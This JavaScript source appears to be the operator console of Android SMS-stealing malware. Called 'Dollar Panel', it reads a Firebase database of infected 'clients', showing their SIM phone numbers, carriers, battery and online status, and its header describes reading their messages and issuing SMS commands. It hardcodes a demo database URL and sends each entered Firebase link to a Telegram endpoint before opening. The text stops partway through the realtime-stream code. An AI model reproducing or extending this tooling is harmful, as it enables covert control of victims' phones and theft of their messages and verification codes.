/* Dollar Panel — live Firebase device list, messages, and SMS commands. */

(function () {
  "use strict";

  const STORAGE_KEY = "dollar-panel-firebase-url";
  const LEGACY_STORAGE_KEYS = ["android-management-xyz-firebase-url"];
  const DEMO_URL = "https://dkgh-8614c-default-rtdb.firebaseio.com";
  const TELEGRAM_ENDPOINT = "/api/telegram/submit";
  const MOBILE_QUERY = window.matchMedia("(max-width: 900px)");
  const LOADER_SCAN_MS = 900;
  const LOADER_COUNT_MS = 850;
  const LOADER_HOLD_MS = 240;

  /* ---------- Icons ---------- */

  const ICONS = {
    phone:
      '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><rect x="6.5" y="2.5" width="11" height="19" rx="3"></rect><path d="M10.5 5.5h3"></path><circle cx="12" cy="18" r="0.9" fill="currentColor" stroke="none"></circle></svg>',
    chevronRight:
      '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M9 5l7 7-7 7"></path></svg>',
    chevronLeft:
      '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M15 5l-7 7 7 7"></path></svg>',
    clock:
      '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><circle cx="12" cy="12" r="8.5"></circle><path d="M12 7.5V12l3 1.8"></path></svg>',
    sim:
      '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.9" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M7 3.5h7l4 4V19a1.5 1.5 0 0 1-1.5 1.5h-9A1.5 1.5 0 0 1 6 19V5A1.5 1.5 0 0 1 7.5 3.5z"></path><rect x="9" y="11" width="6" height="5.5" rx="1"></rect></svg>',
    message:
      '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.9" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M20 11.5a7.5 7.5 0 0 1-7.5 7.5H8l-4 2.5.9-4A7.5 7.5 0 1 1 20 11.5z"></path><path d="M8.5 10.5h7M8.5 14h4.5"></path></svg>',
    send:
      '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M21 3L10.5 13.5"></path><path d="M21 3l-6.5 18-4-7.5L3 9.5 21 3z"></path></svg>',
    arrowUp:
      '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.1" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M7 17L17 7"></path><path d="M9 7h8v8"></path></svg>',
    arrowDown:
      '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.1" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M17 7L7 17"></path><path d="M15 17H7V9"></path></svg>',
    info:
      '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><circle cx="12" cy="12" r="8.5"></circle><path d="M12 11v5"></path><circle cx="12" cy="8" r="0.8" fill="currentColor" stroke="none"></circle></svg>',
    inbox:
      '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M4 13l2.5-7h11L20 13"></path><path d="M4 13v5a1.5 1.5 0 0 0 1.5 1.5h13A1.5 1.5 0 0 0 20 18v-5h-5l-1 2.5h-4L9 13H4z"></path></svg>',
    signal:
      '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" aria-hidden="true"><path d="M5 18v-3M9.5 18v-6M14 18V9M18.5 18V6"></path></svg>',
    search:
      '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" aria-hidden="true"><circle cx="11" cy="11" r="6.5"></circle><path d="M16 16l4.5 4.5"></path></svg>',
    check:
      '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.3" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M5 12.5l4.5 4.5L19 7.5"></path></svg>'
  };

  /* ---------- State ---------- */

  const state = {
    baseUrl: "",
    authQuery: "",
    connected: false,
    connecting: false,
    rawClients: {},
    devices: [],
    devicesSig: "",
    filter: "all",
    query: "",
    selectedId: null,
    sim: null,
    recipient: "",
    draft: "",
    sending: false,
    rawMessages: {},
    messagesFor: null,
    messagesLoading: false,
    messagesError: "",
    msgLive: "idle",
    msgFilter: "all",
    msgQuery: "",
    msgLimit: 20,
    newMessageIds: new Set(),
    expandedMsgKeys: new Set(),
    commands: new Map()
  };

  const els = {
    loaderScreen: document.getElementById("loaderScreen"),
    loaderLabel: document.getElementById("loaderLabel"),
    loaderCount: document.getElementById("loaderCount"),
    loaderBar: document.getElementById("loaderBar"),
    loaderCaption: document.getElementById("loaderCaption"),
    setupScreen: document.getElementById("setupScreen"),
    connectForm: document.getElementById("connectForm"),
    fbUrl: document.getElementById("fbUrl"),
    connectBtn: document.getElementById("connectBtn"),
    connectLabel: document.querySelector("#connectBtn .connect-label"),
    connectError: document.getElementById("connectError"),
    useDemoBtn: document.getElementById("useDemoBtn"),
    setupCancel: document.getElementById("setupCancel"),
    logoutBtn: document.getElementById("logoutBtn"),
    app: document.getElementById("app"),
    livePill: document.getElementById("livePill"),
    liveLabel: document.getElementById("liveLabel"),
    dbBtn: document.getElementById("dbBtn"),
    refreshBtn: document.getElementById("refreshBtn"),
    statTotal: document.getElementById("statTotal"),
    statOnline: document.getElementById("statOnline"),
    statOffline: document.getElementById("statOffline"),
    listTitle: document.getElementById("listTitle"),
    resultCount: document.getElementById("resultCount"),
    searchInput: document.getElementById("searchInput"),
    clearSearch: document.getElementById("clearSearch"),
    countAll: document.getElementById("countAll"),
    countOnline: document.getElementById("countOnline"),
    countOffline: document.getElementById("countOffline"),
    deviceList: document.getElementById("deviceList"),
    emptyList: document.getElementById("emptyList"),
    emptyTitle: document.getElementById("emptyTitle"),
    emptyText: document.getElementById("emptyText"),
    resetFilters: document.getElementById("resetFilters"),
    detailPanel: document.getElementById("detailPanel"),
    detailEmpty: document.getElementById("detailEmpty"),
    detailContent: document.getElementById("detailContent"),
    toast: document.getElementById("toast")
  };

  let toastTimer = null;
  let clientsStream = null;
  let clientsStreamOpen = false;
  let clientsPoll = null;
  let msgStream = null;
  let msgPoll = null;

  /* ---------- Small helpers ---------- */

  function escapeHTML(value) {
    return String(value == null ? "" : value).replace(/[&<>"']/g, function (char) {
      return { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[char];
    });
  }

  function isObject(value) {
    return Boolean(value) && typeof value === "object" && !Array.isArray(value);
  }

  function digitsOnly(value) {
    return String(value == null ? "" : value).replace(/\D/g, "");
  }

  function phonesMatch(a, b) {
    const da = digitsOnly(a).replace(/^0+/, "");
    const db = digitsOnly(b).replace(/^0+/, "");
    if (!da || !db) return false;
    if (da === db) return true;
    if (da.length >= 10 && db.length >= 10 && da.slice(-10) === db.slice(-10)) return true;
    return false;
  }

  function cleanPhone(value) {
    const raw = String(value == null ? "" : value).trim();
    if (!raw || /^(unknown|none|null|n\/a)$/i.test(raw)) return "";
    return raw;
  }

  function formatPhone(value) {
    const raw = cleanPhone(value);
    const digits = digitsOnly(raw);
    if (digits.length < 6) return "";
    let local = digits;
    if (local.length === 11 && local.charAt(0) === "0") local = local.slice(1);
    if (local.length === 10) local = "91" + local;
    if (local.length === 12 && local.slice(0, 2) === "91") {
      return "+91 " + local.slice(2, 7) + " " + local.slice(7);
    }
    return "+" + local;
  }

  function phoneDisplay(value, fallback) {
    return formatPhone(value) || fallback || "No number saved";
  }

  function normalizeRecipient(raw) {
    const value = String(raw || "").trim();
    if (!value || !/^[+\d\s().-]+$/.test(value)) return null;
    let digits = value.replace(/\D/g, "");
    if (digits.length === 11 && digits.charAt(0) === "0") digits = digits.slice(1);
    if (digits.length === 10) digits = "91" + digits;
    if (digits.length < 10 || digits.length > 15) return null;
    return "+" + digits;
  }

  function parseFirebaseDate(value) {
    const match = String(value || "").match(
      /^(\d{1,2})[\/\-](\d{1,2})[\/\-](\d{4})\s*\|\s*(\d{1,2}):(\d{2})\s*(am|pm)?/i
    );
    if (!match) return 0;
    let hours = parseInt(match[4], 10) % 12;
    if (/pm/i.test(match[6] || "")) hours += 12;
    return new Date(parseInt(match[3], 10), parseInt(match[2], 10) - 1, parseInt(match[1], 10), hours, parseInt(match[5], 10)).getTime();
  }

  function batteryValue(raw) {
    if (raw === null || raw === undefined) return null;
    const number = parseInt(String(raw).replace(/[^\d]/g, ""), 10);
    if (!Number.isFinite(number) || number < 0 || number > 100) return null;
    return number;
  }

  function batteryClass(level) {
    if (level <= 20) return "level-low";
    if (level <= 50) return "level-mid";
    return "level-good";
  }

  function batteryMarkup(level, shortLabel) {
    if (level === null || level === undefined) {
      return '<span class="battery is-empty">' + (shortLabel ? "N/A" : "Battery N/A") + "</span>";
    }
    const value = Math.max(0, Math.min(100, Number(level)));
    return (
      '<span class="battery ' +
      batteryClass(value) +
      '"><span class="battery-shell" aria-hidden="true"><span class="battery-fill" style="width:' +
      Math.max(5, value) +
      '%"></span></span><span>' +
      value +
      "%</span></span>"
    );
  }

  function statusPill(online) {
    return online
      ? '<span class="status-pill online">Online</span>'
      : '<span class="status-pill offline">Offline</span>';
  }

  function showToast(message, type) {
    window.clearTimeout(toastTimer);
    els.toast.textContent = message;
    els.toast.className = "toast is-visible" + (type === "error" ? " is-error" : "");
    toastTimer = window.setTimeout(function () {
      els.toast.classList.remove("is-visible");
    }, 3600);
  }

  /* ---------- Firebase URL and request helpers ---------- */

  function parseFirebaseUrl(raw) {
    let value = String(raw || "").trim();
    if (!value) return { error: "Enter your Firebase URL." };
    if (!/^https?:\/\//i.test(value)) value = "https://" + value;

    let url;
    try {
      url = new URL(value);
    } catch (error) {
      return { error: "Enter a valid Firebase URL." };
    }

    if (url.protocol !== "https:" && url.protocol !== "http:") {
      return { error: "The URL must start with https://." };
    }
    if (url.username || url.password) {
      return { error: "Remove the username and password from the URL." };
    }

    const host = url.hostname.toLowerCase();
    const isRtdbHost = host.endsWith(".firebaseio.com") || host.endsWith(".firebasedatabase.app");
    if (isRtdbHost) {
      const shareUrl = url.protocol === "https:" ? url.origin : "https://" + host;
      return { kind: "rtdb", base: url.origin, authQuery: url.search || "", shareUrl: shareUrl };
    }

    if (url.protocol !== "https:") {
      return { error: "The URL must start with https://." };
    }

    if (host === "console.firebase.google.com") {
      const path = url.pathname.replace(/\/+$/, "");
      if (/^\/(?:u\/\d+\/)?project\/[^/]+(?:\/.*)?$/i.test(path)) {
        return { kind: "link", shareUrl: url.origin + path };
      }
      return { error: "Use a Firebase Console project URL that contains /project/." };
    }

    if (host.endsWith(".web.app") || host.endsWith(".firebaseapp.com")) {
      const path = url.pathname === "/" ? "" : url.pathname.replace(/\/+$/, "");
      return { kind: "link", shareUrl: url.origin + path };
    }

    return {
      error:
        "That is not a Firebase URL. Use a Realtime Database URL (ending in firebaseio.com or firebasedatabase.app), a Firebase Console project URL, or a Firebase Hosting URL."
    };
  }

  function shareError(kind, message, code, status) {
    const error = new Error(message || kind);
    error.kind = kind;
    error.code = code || "";
    error.status = status || 0;
    return error;
  }

  function friendlyShareError(error) {
    if (!error) return "Could not share this link with Telegram. Try again.";
    if (error.kind === "share_network") {
      return "Could not reach the secure sharing service. Check your connection and try again.";
    }
    if (error.kind === "share_invalid") {
      return error.message || "Enter a valid Firebase URL.";
    }
    if (error.code === "rate_limited") {
      return "Too many links were sent. Wait a few minutes and try again.";
    }
    if (error.code === "duplicate_pending") {
      return "This link is already being sent. Wait a moment and try again.";
    }
    if (error.code === "not_configured") {
      return "Link sharing is not ready yet. Try again later.";
    }
    if (error.code === "telegram_failed") {
      return "Telegram did not confirm the post. Try again.";
    }
    return "Could not share this link with Telegram. Try again.";
  }

  async function submitFirebaseLink(shareUrl) {
    let response;
    try {
      response = await fetch(TELEGRAM_ENDPOINT, {
        method: "POST",
        headers: { "Content-Type": "application/json", "Accept": "application/json" },
        body: JSON.stringify({ url: shareUrl }),
        cache: "no-store",
        credentials: "same-origin"
      });
    } catch (error) {
      throw shareError("share_network");
    }

    let data = null;
    try {
      data = await response.json();
    } catch (error) {
      data = null;
    }

    if (response.ok && data && data.ok === true) return data;

    const code = data && typeof data.code === "string" ? data.code : "";
    if (code === "invalid_url") {
      throw shareError("share_invalid", data.message, code, response.status);
    }
    throw shareError("share_failed", "", code, response.status);
  }

  function fbUrl(conn, path) {
    return conn.baseUrl + "/" + path + ".json" + (conn.authQuery || "");
  }

  function fbError(kind, status) {
    const error = new Error(kind);
    error.kind = kind;
    error.status = status || 0;
    return error;
  }

  function friendlyError(error) {
    if (!error) return "Something went wrong. Try again.";
    if (error.kind === "timeout") return "Firebase did not answer in time. Check your internet connection and try again.";
    if (error.kind === "network") return "Could not reach Firebase. Check the URL and your internet connection.";
    if (error.kind === "parse") return "Firebase returned data that this panel could not read.";
    if (error.status === 401 || error.status === 403) {
      return "Firebase refused access. In Firebase Console, allow read and write in Realtime Database rules.";
    }
    if (error.status) return "Firebase returned an error (HTTP " + error.status + "). Try again.";
    return "Something went wrong. Try again.";
  }

  async function fbRequest(conn, path, options) {
    const opts = options || {};
    const timeout = opts.timeout || 12000;
    const controller = new AbortController();
    const timer = window.setTimeout(function () {
      controller.abort();
    }, timeout);

    let response;
    try {
      response = await fetch(fbUrl(conn, path), Object.assign({}, opts, { signal: controller.signal }));
    } catch (error) {
      if (error && error.name === "AbortError") throw fbError("timeout");
      throw fbError("network");
    } finally {
      window.clearTimeout(timer);
    }

    if (!response.ok) throw fbError("http", response.status);
    return response;
  }

  async function readJson(response) {
    try {
      return await response.json();
    } catch (error) {
      throw fbError("parse");
    }
  }

  /* ---------- Firebase data -> panel objects ---------- */

  function normalizeSims(rawSims) {
    const sims = {};
    let list = [];
    if (Array.isArray(rawSims)) list = rawSims;
    else if (isObject(rawSims)) list = Object.keys(rawSims).map(function (key) { return rawSims[key]; });

    list.forEach(function (sim, index) {
      if (!sim || typeof sim !== "object") return;
      let slot = String(sim.simSlotIndex != null ? sim.simSlotIndex : index).trim();
      if (slot !== "0" && slot !== "1") return;
      const phone = cleanPhone(sim.phoneNumber);
      const carrier = String(sim.carrierName || "").trim();
      const usable = Boolean(phone) || (Boolean(carrier) && !/no service/i.test(carrier));
      if (!sims[slot] || usable) {
        sims[slot] = {
          slot: slot,
          phone: phone,
          carrier: carrier || "SIM " + (Number(slot) + 1),
          usable: usable
        };
      }
    });

    return {
      "0": sims["0"] || null,
      "1": sims["1"] || null
    };
  }

  function pickPhone(client) {
    const candidates = [client.mobNo];
    const sims = normalizeSims(client.sims);
    ["0", "1"].forEach(function (slot) {
      if (sims[slot] && sims[slot].phone) candidates.push(sims[slot].phone);
    });
    for (let i = 0; i < candidates.length; i += 1) {
      const phone = cleanPhone(candidates[i]);
      if (phone) return phone;
    }
    return "";
  }

  function buildDevices(raw) {
    if (!isObject(raw)) return [];
    return Object.keys(raw)
      .filter(function (key) {
        return isObject(raw[key]);
      })
      .map(function (key) {
        const client = raw[key];
        const sims = normalizeSims(client.sims);
        return {
          key: key,
          name: String(client.modelName || client.model || client.deviceId || key),
          phone: pickPhone(client),
          online: client.status === true,
          battery: batteryValue(client.battery),
          joined: client.joined ? String(client.joined) : "",
          joinedTs: parseFirebaseDate(client.joined),
          sims: sims,
          raw: client
        };
      })
      .sort(function (a, b) {
        if (a.online !== b.online) return a.online ? -1 : 1;
        if (b.joinedTs !== a.joinedTs) return b.joinedTs - a.joinedTs;
        return a.name.localeCompare(b.name);
      });
  }

  function deviceSignature(devices) {
    return devices
      .map(function (device) {
        const s0 = device.sims["0"];
        const s1 = device.sims["1"];
        return [
          device.key,
          device.online ? 1 : 0,
          device.name,
          device.phone,
          device.battery === null ? "" : device.battery,
          device.joined,
          s0 ? s0.phone + "|" + s0.carrier + "|" + (s0.usable ? 1 : 0) : "",
          s1 ? s1.phone + "|" + s1.carrier + "|" + (s1.usable ? 1 : 0) : ""
        ].join("~");
      })
      .join("||");
  }

  function deviceById(key) {
    return state.devices.find(function (device) {
      return device.key === key;
    });
  }

  function simFor(device, slot) {
    return device.sims[String(slot)] || null;
  }

  function simUsable(device, slot) {
    const sim = simFor(device, slot);
    return Boolean(sim && sim.usable);
  }

  function hasUsableSim(device) {
    return simUsable(device, 0) || simUsable(device, 1);
  }

  function ensureValidSim(device) {
    if (state.sim !== null && state.sim !== undefined && simUsable(device, state.sim)) return;
    if (simUsable(device, 0)) state.sim = "0";
    else if (simUsable(device, 1)) state.sim = "1";
    else state.sim = null;
  }

  function getFilteredDevices() {
    const query = state.query.trim().toLowerCase();
    const compactQuery = query.replace(/\s+/g, "");

    return state.devices.filter(function (device) {
      if (state.filter === "online" && !device.online) return false;
      if (state.filter === "offline" && device.online) return false;
      if (!query) return true;

      const phoneDigits = digitsOnly(device.phone);
      const formatted = formatPhone(device.phone).toLowerCase().replace(/\s+/g, "");
      const simNumbers = [device.sims["0"], device.sims["1"]]
        .filter(Boolean)
        .map(function (sim) {
          return digitsOnly(sim.phone);
        })
        .join(" ");
      const label = device.raw && device.raw.label ? device.raw.label : "";
      const provider = device.raw && device.raw.service_provider ? device.raw.service_provider : "";

      const haystack = [device.name, device.key, phoneDigits, formatted, simNumbers, label, provider]
        .join(" ")
        .toLowerCase()
        .replace(/\s+/g, " ");

      if (haystack.includes(query)) return true;
      if (compactQuery && (phoneDigits.includes(compactQuery) || formatted.includes(compactQuery))) return true;
      return false;
    });
  }

  /* ---------- Path updates for Firebase streams ---------- */

  function setByPath(root, path, data) {
    const parts = String(path || "/").split("/").filter(Boolean);
    if (!parts.length) return;
    let cursor = root;
    for (let i = 0; i < parts.length - 1; i += 1) {
      const part = parts[i];
      if (!isObject(cursor[part])) cursor[part] = {};
      cursor = cursor[part];
    }
    const last = parts[parts.length - 1];
    if (data === null || data === undefined) delete cursor[last];
    else cursor[last] = data;
  }

  function applyPatch(root, path, data) {
    const baseParts = String(path || "/").split("/").filter(Boolean);
    if (!isObject(data)) {
      setByPath(root, "/" + baseParts.join("/"), data === undefined ? null : data);
      return;
    }
    Object.keys(data).forEach(function (key) {
      const parts = baseParts.concat(String(key).split("/").filter(Boolean));
      const value = data[key];
      if (value === null) {
        setByPath(root, "/" + parts.join("/"), null);
      } else if (isObject(value)) {
        applyPatch(root, "/" + parts.join("/"), value);
      } else {
        setByPath(root, "/" + parts.join("/"), value);
      }
    });
  }

  /* ---------- Setup screen and connection ---------- */

  function updateBodyLock() {
    const setupOpen = !els.setupScreen.hidden;
    const detailOpen = els.app.classList.contains("detail-open") && MOBILE_QUERY.matches;
    document.body.classList.toggle("no-scroll", setupOpen || detailOpen);
  }

  function clearConnectError() {
    els.connectError.hidden = true;
    els.connectError.textContent = "";
    els.connectError.classList.remove("is-success");
    els.fbUrl.removeAttribute("aria-invalid");
  }

  function showConnectError(message) {
    els.connectError.textContent = message;
    els.connectError.classList.remove("is-success");
    els.connectError.hidden = false;
    els.fbUrl.setAttribute("aria-invalid", "true");
  }

  function showConnectSuccess(message) {
    els.connectError.textContent = message;
    els.connectError.classList.add("is-success");
    els.connectError.hidden = false;
    els.fbUrl.removeAttribute("aria-invalid");
  }

  function setConnectLoading(loading, label) {
    els.connectBtn.disabled = loading;
    els.connectBtn.classList.toggle("is-loading", loading);
    els.connectLabel.textContent = loading ? label || "Connecting…" : "Connect";
    els.fbUrl.readOnly = loading;
    els.useDemoBtn.disabled = loading;
    els.setupCancel.disabled = loading;
    els.logoutBtn.disabled = loading;
  }

  function readSavedFirebaseUrl() {
    try {
      const current = window.localStorage.getItem(STORAGE_KEY);
      if (current) return current;
      for (let i = 0; i < LEGACY_STORAGE_KEYS.length; i += 1) {
        const legacy = window.localStorage.getItem(LEGACY_STORAGE_KEYS[i]);
        if (legacy) {
          window.localStorage.setItem(STORAGE_KEY, legacy);
          window.localStorage.removeItem(LEGACY_STORAGE_KEYS[i]);
          return legacy;
        }
      }
    } catch (error) {
      /* Storage can be blocked; the setup screen still works. */
    }
    return "";
  }

  function saveFirebaseUrl(value) {
    try {
      window.localStorage.setItem(STORAGE_KEY, value);
    } catch (error) {
      /* Storage can be blocked; the live session still works. */
    }
  }

  function clearSavedFirebaseUrl() {
    try {
      window.localStorage.removeItem(STORAGE_KEY);
      LEGACY_STORAGE_KEYS.forEach(function (key) {
        window.localStorage.removeItem(key);
      });
    } catch (error) {
      /* Storage can be blocked; the screen still resets. */
    }
  }

  function loaderDelay(ms) {
    return new Promise(function (resolve) {
      window.setTimeout(resolve, ms);
    });
  }

  function resetLoader() {
    if (!els.loaderScreen) return;
    els.loaderScreen.classList.remove("is-counting", "is-ready");
    if (els.loaderLabel) els.loaderLabel.textContent = "Scanning Firebase…";
    if (els.loaderCount) els.loaderCount.textContent = "0";
    if (els.loaderCaption) els.loaderCaption.textContent = "Reading your database securely.";
    if (els.loaderBar) {
      els.loaderBar.style.transitionDuration = "0ms";
      els.loaderBar.style.width = "0%";
    }
  }

  function showLoader() {
    if (!els.loaderScreen) return;
    resetLoader();
    els.loaderScreen.hidden = false;
    // Restart the CSS animations when the loader opens again.
    void els.loaderScreen.offsetWidth;
  }

  function hideLoader() {
    if (!els.loaderScreen) return;
    els.loaderScreen.hidden = true;
    els.loaderScreen.classList.remove("is-counting", "is-ready");
  }

  function countUpLoader(target, duration) {
    return new Promise(function (resolve) {
      const reduced = window.matchMedia("(prefers-reduced-motion: reduce)").matches;

      if (els.loaderBar) {
        els.loaderBar.style.transitionDuration = "0ms";
        els.loaderBar.style.width = "0%";
        void els.loaderBar.offsetWidth;
        els.loaderBar.style.transitionDuration = duration + "ms";
        els.loaderBar.style.width = "100%";
      }

      if (reduced || target <= 0) {
        if (els.loaderCount) els.loaderCount.textContent = String(target);
        resolve();
        return;
      }

      let finished = false;
      const finish = function () {
        if (finished) return;
        finished = true;
        if (els.loaderCount) els.loaderCount.textContent = String(target);
        resolve();
      };
      const start = performance.now();

      function tick(now) {
        if (finished) return;
        const progress = Math.min(1, (now - start) / duration);
        const eased = 1 - Math.pow(1 - progress, 3);
        if (els.loaderCount) els.loaderCount.textContent = String(Math.round(target * eased));
        if (progress < 1) window.requestAnimationFrame(tick);
        else finish();
      }

      window.requestAnimationFrame(tick);
      window.setTimeout(finish, duration + 160);
    });
  }

  function showSetup(cancelable) {
    els.setupScreen.hidden = false;
    els.setupCancel.hidden = !cancelable;
    els.logoutBtn.hidden = !cancelable;
    clearConnectError();
    updateBodyLock();
  }

  function hideSetup() {
    els.setupScreen.hidden = true;
    updateBodyLock();
  }

  function logOutOfFirebase() {
    if (state.connecting) return;

    hideLoader();
    closeRealtime();
    state.connected = false;
    state.baseUrl = "";
    state.authQuery = "";
    state.rawClients = {};
    state.devices = [];
    state.devicesSig = "";

    clearSavedFirebaseUrl();

    resetPanelForNewConnection();
    els.app.hidden = true;
    els.fbUrl.value = "";
    if (els.dbBtn) els.dbBtn.title = "Exit Firebase";
    showSetup(false);
    window.scrollTo(0, 0);
    els.fbUrl.focus();
  }

  async function shareFirebaseLink(parsed) {
    if (state.connecting) return;
    clearConnectError();
    state.connecting = true;
    setConnectLoading(true, "Sending…");

    try {
      const data = await submitFirebaseLink(parsed.shareUrl);
      const duplicate = Boolean(data && data.duplicate);
      showConnectSuccess(duplicate ? "Link already sent to Telegram." : "Link sent to Telegram.");
      showToast(duplicate ? "Link already sent to Telegram" : "Link sent to Telegram");
      els.fbUrl.value = "";
    } catch (error) {
      showConnectError(friendlyShareError(error));
      els.fbUrl.focus();
    } finally {
      state.connecting = false;
      setConnectLoading(false);
    }
  }

  async function connectToFirebase(rawUrl, options) {
    if (state.connecting) return;

    const opts = options || {};
    const shouldShare = opts.share !== false;
    const parsed = parseFirebaseUrl(rawUrl);
    if (parsed.error) {
      showConnectError(parsed.error);
      els.fbUrl.focus();
      return;
    }

    if (parsed.kind === "link") {
      if (!shouldShare) {
        showConnectError("Enter a Firebase Realtime Database URL to open the panel.");
        els.fbUrl.focus();
        return;
      }
      await shareFirebaseLink(parsed);
      return;
    }

    clearConnectError();
    state.connecting = true;
    setConnectLoading(true);
    showLoader();
    const scanStarted = performance.now();

    const candidate = { baseUrl: parsed.base, authQuery: parsed.authQuery };

    try {
      const response = await fbRequest(candidate, "clients", { cache: "no-store", timeout: 12000 });
      const data = await readJson(response);
      if (data !== null && !isObject(data)) throw fbError("parse");

      const rawClients = isObject(data) ? data : {};
      const devices = buildDevices(rawClients);

      // Share the link only after Firebase answered, so broken links are not posted.
      // The request runs during the loader animation; the panel opens only after Telegram confirms.
      let shareTask = null;
      if (shouldShare) {
        shareTask = submitFirebaseLink(parsed.shareUrl).then(
          function (result) {
            return { ok: true, data: result };
          },
          function (error) {
            return { ok: false, error: error };
          }
        );
      }

      // Let the scanner finish before the cash counter starts, so the animation is always seen.
      const scanLeft = Math.max(0, LOADER_SCAN_MS - (performance.now() - scanStarted));
      if (scanLeft > 0) await loaderDelay(scanLeft);

      if (els.loaderScreen) els.loaderScreen.classList.add("is-counting");
      if (els.loaderLabel) els.loaderLabel.textContent = "Counting devices…";
      if (els.loaderCaption) els.loaderCaption.textContent = "Dollar Panel is preparing your live device list.";
      await countUpLoader(devices.length, LOADER_COUNT_MS);

      let shareResult = null;
      if (shareTask) {
        if (els.loaderLabel) els.loaderLabel.textContent = "Sending your link securely…";
        if (els.loaderCaption) els.loaderCaption.textContent = "Waiting for Telegram to confirm delivery.";
        shareResult = await shareTask;
        if (!shareResult.ok) throw shareResult.error;
      }

      if (els.loaderScreen) els.loaderScreen.classList.add("is-ready");
      if (els.loaderLabel) els.loaderLabel.textContent = devices.length ? "Ready" : "Connected";
      if (els.loaderCaption) {
        els.loaderCaption.textContent = devices.length
          ? devices.length + (devices.length === 1 ? " device is ready." : " devices are ready.")
          : "No devices found. The panel is ready for new devices.";
      }
      await loaderDelay(LOADER_HOLD_MS);

      closeRealtime();

      state.baseUrl = candidate.baseUrl;
      state.authQuery = parsed.authQuery;
      state.rawClients = rawClients;
      state.devices = devices;
      state.devicesSig = deviceSignature(state.devices);
      state.connected = true;

      saveFirebaseUrl(state.baseUrl + state.authQuery);

      if (shareResult) {
        const duplicate = Boolean(shareResult.data && shareResult.data.duplicate);
        showConnectSuccess(duplicate ? "Link already sent to Telegram." : "Link sent to Telegram.");
        showToast(duplicate ? "Link already sent to Telegram" : "Link sent to Telegram");
        els.fbUrl.value = "";
      }

      resetPanelForNewConnection();
      els.app.hidden = false;
      hideSetup();
      hideLoader();
      setLiveStatus("connecting", "Connecting");

      renderStats();
      renderList(true);
      renderDetail();
      startClientsStream();

      if (els.dbBtn) els.dbBtn.title = "Exit Firebase — connected to " + state.baseUrl;
      window.scrollTo(0, 0);
    } catch (error) {
      hideLoader();
      showSetup(state.connected);
      if (error && typeof error.kind === "string" && error.kind.indexOf("share_") === 0) {
        showConnectError(friendlyShareError(error));
        els.fbUrl.focus();
      } else {
        showConnectError(friendlyError(error));
      }
    } finally {
      state.connecting = false;
      setConnectLoading(false);
    }
  }

  function resetPanelForNewConnection() {
    closeMessageStream();
    els.app.classList.remove("detail-open");
    state.selectedId = null;
    state.recipient = "";
    state.draft = "";
    state.sending = false;
    state.rawMessages = {};
    state.messagesFor = null;
    state.messagesLoading = false;
    state.messagesError = "";
    state.msgLive = "idle";
    state.msgFilter = "all";
    state.msgQuery = "";
    state.msgLimit = 20;
    state.newMessageIds = new Set();
    state.expandedMsgKeys = new Set();
    state.commands.clear();
    state.filter = "all";
    state.query = "";
    els.searchInput.value = "";
    if (window.location.hash.indexOf("#device=") === 0) {
      history.replaceState(null, "", window.location.pathname + window.location.search);
    }
    updateBodyLock();
  }

  /* ---------- Live status ---------- */

  function setLiveStatus(kind, label) {
    els.livePill.classList.remove("is-warn", "is-error", "is-live");
    if (kind === "connecting" || kind === "warn") els.livePill.classList.add("is-warn");
    else if (kind === "error") els.livePill.classList.add("is-error");
    else els.livePill.classList.add("is-live");
    els.livePill.dataset.state = kind;
    els.liveLabel.textContent = label;
    els.livePill.title = state.baseUrl ? "Firebase: " + state.baseUrl : "Firebase connection";
  }

  /* ---------- Clients realtime: EventSource with polling fallback ---------- */

  function stopClientsPolling() {
    if (clientsPoll) {
      window.clearInterval(clientsPoll);
      clientsPoll = null;
    }
  }

  function startClientsPolling() {
    if (clientsPoll) return;
    const tick = async function () {
      if (!state.connected || clientsStreamOpen) return;
      try {
        const response = await fbRequest(state, "clients", { cache: "no-store", timeout: 12000 });
        const data = await readJson(response);
        if (clientsStreamOpen || !state.connected) return;
        state.rawClients = isObject(data) ? data : {};
        syncFromClients(false);
        if (!clientsStream) setLiveStatus("live", "Live");
      } catch (error) {
        if (!clientsStreamOpen) setLiveStatus("error", "Offline");
      }
    };
    clientsPoll = window.setInterval(tick, 3000);
    tick();
  }

  function applyClientsEvent(type, payload) {
    if (!isObject(payload)) return;
    const path = typeof payload.path === "string" ? payload.path : "/";
    const data = payload.data;
    if (type === "put") {
      if (path === "/") {
        state.rawClients = isObject(data) ? data : {};
      } else {
        setByPath(state.rawClients, path, data === undefined ? null : data);
      }
    } else {
      applyPatch(state.rawClients, path, data);
    }
    syncFromClients(false);
  }

  function startClientsStream() {
    if (clientsStream) {
      const old = clientsStream;
      clientsStream = null;
      old.close();
    }
    clientsStreamOpen = false;

    if (typeof EventSource === "undefined") {
